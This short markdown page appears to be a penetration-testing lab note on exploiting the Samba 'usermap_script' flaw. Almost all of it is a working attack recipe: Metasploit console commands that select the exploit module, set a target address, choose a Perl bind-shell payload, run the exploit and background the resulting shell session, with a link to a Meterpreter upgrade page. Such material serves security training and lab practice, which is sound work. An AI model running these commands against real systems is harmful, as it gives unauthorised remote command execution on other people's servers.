# Samba usermap remote command execution

## Pre requisites
[Metasploit](metasploit)
## Intro

## Activity

Samba usermap_script
--------------------

    search samba
    use multi/samba/usermap_script
    set RHOST 192.168.99.100
    show payloads
    set payload cmd/unix/bind_perl
    exploit
ctrl z to make it a background session

## Extensions
[Meterpreter Shell Upgrade](meterpreter-shell-upgrade)
